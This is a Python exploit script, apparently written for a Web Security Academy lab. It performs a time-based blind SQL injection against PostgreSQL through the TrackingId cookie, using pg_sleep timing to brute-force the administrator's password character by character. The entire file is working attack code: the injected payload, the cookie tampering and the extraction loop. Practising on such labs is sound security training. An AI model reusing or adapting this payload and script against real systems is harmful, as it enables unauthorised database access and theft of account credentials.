from pwn import *
import requests
import signal
import time
import sys
import string

def def_handler(sig, frame):
    print("\n\n[!] Saliendo...\n")
    sys.exit(1)

signal.signal(signal.SIGINT, def_handler)

URL = "https://0ae1001e049411fe80b1675700f40033.web-security-academy.net/"
INITIAL_TRACKING_ID = "fCpeGIdh5pUjsZLy"
SESSION_COOKIE = "1PPm06yOxDFLoVngCpcPBS0tIR5Ub0cs"
characters = string.ascii_lowercase + string.digits

def make_request():
    password = ""

    p1 = log.progress("Fuerza bruta")
    p1.status("Iniciando ataque de fuerza bruta...")
    time.sleep(1)

    p2 = log.progress("Password")

    for position in range(1, 21): #rango de password 
        for character in characters:
            payload = (
                f"' || (SELECT CASE WHEN (SUBSTRING(password,{position},1)='{character}') "
                f"THEN pg_sleep(5) ELSE pg_sleep(0) END FROM users WHERE username='administrator') || '"
            )

            cookies = {
                "TrackingId": INITIAL_TRACKING_ID + payload,
                "session": SESSION_COOKIE,
            }

            p1.status(f"Posición {position} | Probando: '{character}'")

            time_start = time.time()
            try:
                requests.get(URL, cookies=cookies, timeout=15)
            except requests.RequestException as e:
                p1.status(f"Error de red: {e}")
                continue
            time_end = time.time()

            if time_end - time_start > 4:
                password += character
                p2.status(password)
                break

if __name__ == "__main__":
    make_request()
